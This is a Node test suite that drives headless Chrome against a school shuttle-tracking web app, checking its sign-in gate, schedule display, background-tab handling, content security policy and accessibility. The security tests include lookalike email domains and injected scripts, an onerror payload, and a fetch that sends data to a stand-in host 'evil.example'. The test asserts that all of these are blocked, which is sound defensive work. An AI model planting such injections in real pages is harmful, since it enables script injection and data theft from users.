// Opens the real website in Chrome and tries it as different visitors. Google's sign-in code is
// replaced by a small stand-in, so any account can be tried and nothing reaches the real project.
//   node --test tests/site.test.mjs      (set CHROME to use another browser)
import { test, before, after } from 'node:test';
import assert from 'node:assert/strict';
import http from 'node:http';
import path from 'node:path';
import os from 'node:os';
import { spawn } from 'node:child_process';
import { existsSync, mkdtempSync, readdirSync, readFileSync, rmSync } from 'node:fs';
import { readFile } from 'node:fs/promises';
import { fileURLToPath } from 'node:url';

const root = fileURLToPath(new URL('..', import.meta.url));
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

/* ---------- The stand-in for Google ---------- */
const SDK = {
  'firebase-app.js': 'export const initializeApp = () => ({});',
  'firebase-firestore.js': `
    export const getFirestore = () => ({});
    export const doc = (db, ...p) => p.join('/');
    export const getDoc = async () => { throw { code: 'permission-denied' }; };
    window.db = { listening: 0, starts: 0 };
    export const onSnapshot = (ref, ok) => {
      const db = window.db; let on = true; db.listening++; db.starts++;
      db.send = (d) => on && ok({ exists: () => d != null, metadata: {}, data: () => ({ ...d, updatedAt: { toMillis: () => Date.now() } }) });
      setTimeout(() => db.send(window.VAN ?? null), 50);
      return () => { if (on) db.listening--; on = false; };
    };`,
  'firebase-auth.js': `
    const a = { currentUser: JSON.parse(localStorage.getItem('session')), fn: null };
    export const getAuth = () => a;
    export const getIdTokenResult = async (u) => { const n = Math.floor(Date.now() / 1000); return { claims: { iat: n, auth_time: n - (u.days ?? 0) * 86400 } }; };
    export const onIdTokenChanged = (x, f) => { a.fn = f; setTimeout(() => f(a.currentUser), 20); };
    export const getRedirectResult = async () => null;
    export class GoogleAuthProvider { setCustomParameters() {} }
    const set = (u) => { a.currentUser = u; localStorage.setItem('session', JSON.stringify(u)); a.fn(u); };
    export const signInWithPopup = async () => set(window.PICK);
    export const signOut = async () => set(null);`,
};
const student = { uid: 'u', email: 'student@mxschool.edu', emailVerified: true, displayName: 'Test Student', photoURL: null };

/* ---------- Chrome ---------- */
const TYPES = { '.html': 'text/html', '.js': 'text/javascript', '.css': 'text/css', '.json': 'application/json', '.svg': 'image/svg+xml', '.png': 'image/png', '.webmanifest': 'application/manifest+json' };
const CHROME = process.env.CHROME ?? ['/Applications/Google Chrome.app/Contents/MacOS/Google Chrome', '/usr/bin/google-chrome'].find(existsSync) ?? 'google-chrome';
let server, base, chrome, folder, socket, count = 0;
const waiting = new Map(), sessions = new Map();
const call = (method, params = {}, sessionId) => new Promise((resolve, reject) => {
  waiting.set(++count, { resolve, reject, method });
  socket.send(JSON.stringify({ id: count, method, params, sessionId }));
});

before(async () => {
  server = http.createServer(async (req, res) => {
    const p = decodeURIComponent(new URL(req.url, 'http://x').pathname);
    try {
      const body = p === '/__frame' ? '<iframe src="/" width="400" height="800"></iframe>' : await readFile(path.join(root, p.endsWith('/') ? `${p}index.html` : p));
      res.writeHead(200, { 'content-type': TYPES[path.extname(p)] ?? 'text/html', 'cache-control': 'no-store' }).end(body);
    } catch { res.writeHead(404).end(); }
  }).listen(0, '127.0.0.1');
  await new Promise((r) => server.once('listening', r));
  base = `http://127.0.0.1:${server.address().port}/`;
  folder = mkdtempSync(path.join(os.tmpdir(), 'striperide-'));
  chrome = spawn(CHROME, ['--headless=new', '--remote-debugging-port=0', '--no-first-run', '--enable-unsafe-swiftshader', `--user-data-dir=${folder}`, 'about:blank'], { stdio: 'ignore' });
  const file = path.join(folder, 'DevToolsActivePort');
  for (let i = 0; !existsSync(file) || !readFileSync(file, 'utf8').includes('\n'); i++) { assert.ok(i < 300, 'Chrome didn’t start'); await sleep(100); }
  const [port, address] = readFileSync(file, 'utf8').trim().split('\n');
  socket = new WebSocket(`ws://127.0.0.1:${port}${address}`);
  await new Promise((r) => { socket.onopen = r; });
  socket.onmessage = ({ data }) => {
    const m = JSON.parse(data), w = waiting.get(m.id);
    if (w) { waiting.delete(m.id); if (m.error) w.reject(new Error(`${w.method}: ${m.error.message}`)); else w.resolve(m.result); } else sessions.get(m.sessionId)?.(m.method, m.params);
  };
});
after(async () => {
  const gone = new Promise((r) => chrome.once('exit', r));
  chrome.kill();
  await gone;
  server.close();
  rmSync(folder, { recursive: true, force: true, maxRetries: 5 });
});

/**
 * A fresh visitor. `now` is the time they visit, `zone` their time zone, `user` who is already
 * signed in, `pick` the account they choose at Google, `van` what the shuttle's phone sent last.
 */
async function visit(where, { user = null, pick = null, van = null, now, zone, daysOff, width = 375, height = 812, setup = '' } = {}, use) {
  const { browserContextId } = await call('Target.createBrowserContext');
  const { targetId } = await call('Target.createTarget', { url: 'about:blank', browserContextId });
  const { sessionId } = await call('Target.attachToTarget', { targetId, flatten: true });
  const send = (method, params) => call(method, params, sessionId);
  const page = { asked: [], errors: [], send };
  sessions.set(sessionId, (method, p) => {
    if (method === 'Runtime.exceptionThrown') page.errors.push(p.exceptionDetails.exception?.description ?? p.exceptionDetails.text);
    if (method !== 'Fetch.requestPaused') return;
    const { url } = p.request, sdk = url.match(/^https:\/\/www\.gstatic\.com\/firebasejs\/[\d.]+\/(.+)$/);
    page.asked.push(url);
    const reply = (type, body) => send('Fetch.fulfillRequest', { requestId: p.requestId, responseCode: 200, responseHeaders: [{ name: 'content-type', value: type }, { name: 'access-control-allow-origin', value: '*' }], body: Buffer.from(body).toString('base64') });
    const done = sdk ? reply('text/javascript', SDK[sdk[1]])
      : daysOff && url.includes('days-off.json') ? reply('application/json', JSON.stringify(daysOff))
        : url.startsWith(base) || url.startsWith('blob:') || url.startsWith('data:') ? send('Fetch.continueRequest', { requestId: p.requestId })
          : send('Fetch.failRequest', { requestId: p.requestId, errorReason: 'BlockedByClient' });
    done.catch(() => {}); // the page has moved on
  });
  const run = async (code) => {
    const r = await send('Runtime.evaluate', { expression: `(async () => { ${code} })()`, awaitPromise: true, returnByValue: true });
    if (r.exceptionDetails) throw new Error(r.exceptionDetails.exception?.description);
    return r.result.value;
  };
  const until = async (what, code) => {
    for (let i = 0; i < 150; i++) {
      const v = await run(code).catch(() => null); // the page may be between two addresses
      if (v) return v;
      await sleep(100);
    }
    throw new Error(`Never happened: ${what}\n${await run('return document.body?.innerText').catch(String)}\n${page.errors.join('\n')}`);
  };
  try {
    for (const domain of ['Page', 'Runtime', 'Network']) await send(`${domain}.enable`);
    await send('Network.setBypassServiceWorker', { bypass: true }); // its requests can't be stood in for
    await send('Fetch.enable');
    await send('Emulation.setDeviceMetricsOverride', { width, height, deviceScaleFactor: 1, mobile: width < 700 });
    if (zone) await send('Emulation.setTimezoneOverride', { timezoneId: zone });
    await send('Page.addScriptToEvaluateOnNewDocument', { source: `
      window.PICK = ${JSON.stringify(pick)}; window.VAN = ${JSON.stringify(van)}; window.blocked = [];
      addEventListener('securitypolicyviolation', (e) => window.blocked.push(e.violatedDirective + ' ' + (e.blockedURI || 'inline')));
      if (location.protocol === 'http:' && !sessionStorage.getItem('begun')) { sessionStorage.setItem('begun', '1'); localStorage.setItem('session', ${JSON.stringify(JSON.stringify(user))}); }
      ${now ? `{ const Real = Date, shift = ${Date.parse(now)} - Real.now(); window.Date = class extends Real { constructor(...a) { super(...(a.length ? a : [Real.now() + shift])); } static now() { return Real.now() + shift; } }; }` : ''}
      ${setup}` });
    await send('Page.navigate', { url: base + where });
    return await use({ ...page, run, until });
  } finally {
    sessions.delete(sessionId);
    await call('Target.disposeBrowserContext', { browserContextId });
  }
}

const text = (sel) => `return document.querySelector(${JSON.stringify(sel)})?.textContent ?? ''`;
const ATTACHED = "document.querySelectorAll('.panel, .map, .tabbar').length";
const gateAsks = (p) => p.until('the login page asks', "return document.querySelector('[data-gate]')?.dataset.state === 'ask'");
const inside = (p) => p.until('the app opens', `return !document.querySelector('[data-gate]') && ${ATTACHED} >= 5 && document.body.dataset.van && document.body.dataset.van !== 'connecting'`);
const appFiles = (p) => p.asked.filter((u) => /main\.js|map\.js|account\.js|tracker\.js|concord|three/.test(u));
const together = { concurrency: 3 };
const VAN = { active: true, lat: 42.4712, lng: -71.3563, speed: 11, heading: 160, accuracy: 6, next: 1 };
const MONDAY_9AM = '2027-01-04T14:00:00Z', MONDAY_4PM = '2027-01-04T21:00:00Z';

/* ---------- Getting in ---------- */
test('the login page', together, async (t) => {
  for (const where of ['', '#times', 'index.html?demo', 'pickup.html']) {
    t.test(`signed out: /${where} shows only the login`, () => visit(where, {}, async (p) => {
      await gateAsks(p);
      assert.equal(await p.run(`return ${ATTACHED}`), 0);
      assert.deepEqual(appFiles(p), []);
    }));
  }
  const wrong = {
    'a Gmail account': { email: 'someone@gmail.com' }, 'an unverified address': { emailVerified: false }, 'a lookalike ending': { email: 'a@mxschool.edu.evil.com' },
    'a lookalike start': { email: 'a@notmxschool.edu' }, 'a subdomain': { email: 'a@x.mxschool.edu' }, 'no email': { email: null },
  };
  for (const [name, o] of Object.entries(wrong)) {
    t.test(`${name} is turned away`, () => visit('', { pick: { ...student, ...o } }, async (p) => {
      await gateAsks(p);
      await p.run("document.querySelector('[data-gate-signin]').click()");
      await p.until('a reason', "return /isn’t a Middlesex account/.test(document.querySelector('[data-gate-error]').textContent)");
      assert.deepEqual([await p.run(`return ${ATTACHED}`), await p.run("return localStorage.getItem('session')")], [0, 'null']);
      assert.deepEqual(appFiles(p), []);
    }));
  }
  t.test('a sign-in from a month ago has ended', () => visit('', { user: { ...student, days: 31 } }, async (p) => {
    await p.until('a reason', "return /30 days/.test(document.querySelector('[data-gate-error]')?.textContent)");
    assert.deepEqual(appFiles(p), []);
  }));
  t.test('a made-up saved user changes nothing', () => visit('', { setup: "localStorage.setItem('striperide.demoUser', '{\"uid\":\"x\",\"email\":\"a@mxschool.edu\"}');" }, async (p) => {
    await gateAsks(p);
    assert.deepEqual(appFiles(p), []);
  }));
  t.test('inside another page it stays shut, even when signed in', () => visit('__frame', { user: student }, async (p) => {
    const seen = await p.until('a message', "return frames[0].document.querySelector('[data-gate-error]')?.textContent");
    assert.match(seen, /in its own tab/);
    await sleep(500);
    assert.equal(await p.run("return frames[0].document.querySelectorAll('.panel').length"), 0);
  }));
  t.test('a Middlesex student gets in, looks around, and signs out', () => visit('', { pick: student }, async (p) => {
    await gateAsks(p);
    await p.run("document.querySelector('[data-gate-signin]').click()");
    await inside(p);
    await p.run("document.querySelector('[data-tab=times]').click()");
    await p.until('three rides', "return document.body.dataset.view === 'times' && document.querySelectorAll('[data-runs] tr').length === 3");
    await p.run("document.querySelector('[data-account-toggle]').click(); document.querySelector('[data-signout]').click()");
    await gateAsks(p);
    assert.equal(await p.run(`return ${ATTACHED}`), 0);
    assert.deepEqual(p.errors, []);
  }));
});

/* ---------- Hours, breaks and time zones ---------- */
const times = async (p) => {
  await inside(p);
  await p.until('the times', `${text('[data-times-status]')}`);
  await sleep(2200); // the panel refreshes every two seconds, after the days off have loaded
  return p.run(`const q = (s) => document.querySelector(s).textContent; return { status: q('[data-times-status]'), title: q('[data-runs-title]'), first: q('[data-runs] td') , zone: !document.querySelector('[data-zone]').hidden,
    label: q('[data-status-label]'), eta: q('[data-eta-num]') + ' ' + q('[data-eta-unit]'), time: q('[data-eta-time]'), van: document.body.dataset.van }`);
};
test('hours and days off', together, async (t) => {
  const quiet = { active: false };
  for (const [zone, here] of [['America/New_York', true], ['America/Los_Angeles', false], ['Asia/Shanghai', false]]) {
    t.test(`Concord’s hours, seen from ${zone}`, () => visit('#times', { user: student, van: quiet, now: MONDAY_9AM, zone }, async (p) => {
      assert.deepEqual(await times(p), { status: 'Starts today at 3:45 pm.', title: 'First rides today', first: '~3:45 pm', zone: !here, label: 'Not running right now', eta: '~3:45 pm', time: 'From Curtis Center', van: 'off' });
    }));
  }
  t.test('open, but the van isn’t sharing', () => visit('', { user: student, van: quiet, now: MONDAY_4PM, zone: 'Asia/Shanghai' }, async (p) => {
    await inside(p);
    assert.equal(await p.run(text('[data-status-label]')), 'The van isn’t sharing its location');
    assert.equal(await p.run(text('[data-eta-time]')), 'Service until 7:15 pm');
  }));
  const off = [{ from: '2026-12-19', to: '2027-01-05', name: 'Winter break' }];
  t.test('a break: says so, and hides the van even if its phone is on', () => visit('#times', { user: student, van: VAN, now: MONDAY_4PM, daysOff: off }, async (p) => {
    const { zone, ...s } = await times(p);
    assert.deepEqual(s, { status: 'No shuttle today: Winter break. Back on Wednesday.', title: 'First rides on Wednesday', first: '~3:45 pm', label: 'No shuttle today', eta: '~3:45 pm', time: 'Wednesday, Curtis Center', van: 'off' });
    assert.ok(await p.run("const l = document.querySelector('[data-status-label]'); return l.scrollWidth <= l.clientWidth + 1"));
    assert.deepEqual(p.errors, []);
  }));
  t.test('the day before a break ends', () => visit('#times', { user: student, van: quiet, now: '2027-01-05T21:00:00Z', daysOff: off }, async (p) => {
    assert.equal((await times(p)).status, 'No shuttle today: Winter break. Back tomorrow.');
  }));
  t.test('a mistake in the file doesn’t break the page', () => visit('', { user: student, van: VAN, now: MONDAY_4PM, daysOff: [{ from: 'Monday' }] }, async (p) => {
    await inside(p);
    assert.equal(await p.run('return document.body.dataset.van'), 'live');
  }));
});

/* ---------- Pages nobody is looking at ---------- */
const HIDE = "const hide = (v) => { Object.defineProperty(document, 'hidden', { value: v, configurable: true }); document.dispatchEvent(new Event('visibilitychange')); };";
test('hidden pages', together, async (t) => {
  t.test('stop reading the database after a minute, and catch up when they’re back', () => visit('', {
    user: student, van: VAN, now: MONDAY_4PM, setup: 'const wait = setTimeout; window.setTimeout = (f, ms, ...a) => wait(f, ms === 60000 ? 300 : ms, ...a);',
  }, async (p) => {
    await inside(p);
    await p.run(`${HIDE} hide(true)`);
    await p.until('it stops', 'return db.listening === 0');
    await p.run(`${HIDE} hide(false)`);
    await p.until('it starts again', "return db.listening === 1 && db.starts === 2 && document.body.dataset.van === 'live'");
  }));
  t.test('a phone that froze the page starts over', () => visit('', { user: student, van: VAN, now: MONDAY_4PM }, async (p) => {
    await inside(p);
    await p.run(`${HIDE} hide(true); const real = Date.now; Date.now = () => real() + 3600000; hide(false)`);
    assert.deepEqual(await p.run('return [db.listening, db.starts]'), [1, 2]);
    await p.until('live again', "return document.body.dataset.van === 'live'");
  }));
  t.test('a quick look at another app changes nothing', () => visit('', { user: student, van: VAN, now: MONDAY_4PM }, async (p) => {
    await inside(p);
    await p.run(`${HIDE} hide(true); hide(false)`);
    assert.deepEqual(await p.run('return [db.listening, db.starts, document.body.dataset.van]'), [1, 1, 'live']);
  }));
});

/* ---------- What the page may load ---------- */
test('only trusted code runs', together, async (t) => {
  t.test('the app itself needs nothing that is blocked', () => visit('', { user: student, van: VAN, now: MONDAY_4PM }, async (p) => {
    await inside(p);
    await p.until('the map', "return document.querySelector('[data-map-canvas]').width > 300 && document.querySelector('[data-map-fallback]').hidden");
    await sleep(1500);
    assert.deepEqual(await p.run('return blocked'), []);
    assert.deepEqual(p.errors, []);
  }));
  t.test('a script someone slipped in doesn’t run, and can’t send anything out', () => visit('', {}, async (p) => {
    await gateAsks(p);
    await p.run(`
      const add = (o) => document.body.append(Object.assign(document.createElement('script'), o));
      add({ textContent: 'window.hacked = 1' }); add({ src: 'https://evil.example/x.js' }); add({ src: 'https://www.gstatic.com/other/x.js' });
      document.body.insertAdjacentHTML('beforeend', '<img src="data:," onerror="window.hacked = 2">');
      await fetch('https://evil.example/?van=1').catch(() => {});`);
    await p.until('all of them blocked', 'return blocked.length >= 5');
    assert.equal(await p.run('return window.hacked'), undefined);
    assert.ok(!p.asked.some((u) => /evil|other/.test(u)));
  }));
  t.test('every file is asked for under one version', () => {
    const seen = {};
    const files = ['index.html', ...readdirSync(path.join(root, 'assets/js')).filter((f) => f !== 'pickup.js').map((f) => `assets/js/${f}`)];
    for (const f of files) for (const [, name, v] of readFileSync(path.join(root, f), 'utf8').matchAll(/(?<![\w-])([\w-]+\.(?:js|css|json))\?v=(\d+)/g)) (seen[name] ??= new Set()).add(v);
    assert.deepEqual(Object.entries(seen).filter(([, v]) => v.size > 1).map(([n]) => n), []);
  });
});

/* ---------- Accessibility ---------- */
const AUDIT = `
  const parse = (s) => { const m = s.match(/[\\d.]+/g).map(Number); return [m[0], m[1], m[2], m[3] ?? 1]; };
  const over = (f, b) => [0, 1, 2].map((i) => f[i] * f[3] + b[i] * (1 - f[3]));
  const behind = (e) => { const up = []; for (; e; e = e.parentElement) up.push(parse(getComputedStyle(e).backgroundColor)); return up.reverse().reduce((b, f) => over(f, b), [0, 0, 0]); };
  const light = (c) => { const [r, g, b] = c.map((v) => ((v /= 255) <= 0.03928 ? v / 12.92 : ((v + 0.055) / 1.055) ** 2.4)); return 0.2126 * r + 0.7152 * g + 0.0722 * b; };
  const problems = [];
  for (const e of document.querySelectorAll('body *')) {
    const r = e.getBoundingClientRect(), s = getComputedStyle(e);
    if (!r.width || !r.height || s.visibility === 'hidden' || e.closest('[aria-hidden=true], [inert], .sr-only, .skip')) continue;
    const says = e.textContent.trim().slice(0, 30);
    // The chosen view's button sits on a white thumb, which isn't its parent.
    if ([...e.childNodes].some((n) => n.nodeType === 3 && n.textContent.trim()) && !e.matches('[data-mode][aria-pressed=true]')) {
      const b = behind(e), f = over(parse(s.color), b), [hi, lo] = [light(f), light(b)].sort((x, y) => y - x), ratio = (hi + 0.05) / (lo + 0.05);
      const big = parseFloat(s.fontSize) >= 24 || (parseFloat(s.fontSize) >= 18.66 && s.fontWeight >= 700);
      if (ratio < (big ? 3 : 4.5)) problems.push('faint: ' + says + ' ' + ratio.toFixed(2));
    }
    if (e.matches('a, button')) {
      if (r.width < 24 || r.height < 24) problems.push('small: ' + says + ' ' + Math.round(r.width) + 'x' + Math.round(r.height));
      if (!e.getAttribute('aria-label') && !says) problems.push('no name: ' + e.outerHTML.slice(0, 80));
    }
  }
  const panel = document.querySelector('.panel.is-active');
  if (document.documentElement.scrollWidth > innerWidth || (panel && panel.scrollWidth > panel.clientWidth)) problems.push('wider than the screen');
  if (document.querySelectorAll('h1').length !== 1) problems.push('needs one main heading');
  return problems;`;
test('readable and reachable', together, async (t) => {
  // 320 wide is also what a laptop shows at 400% zoom.
  for (const [width, height] of [[320, 640], [375, 812], [1280, 800]]) {
    t.test(`login page at ${width}`, () => visit('', { width, height }, async (p) => { await gateAsks(p); assert.deepEqual(await p.run(AUDIT), []); }));
    for (const tab of ['live', 'stops', 'times']) {
      t.test(`${tab} at ${width}`, () => visit(`#${tab}`, { user: student, van: VAN, now: MONDAY_4PM, zone: 'Asia/Shanghai', width, height }, async (p) => {
        await inside(p);
        await sleep(2500); // the opening animation
        assert.deepEqual(await p.run(AUDIT), []);
      }));
    }
  }
});
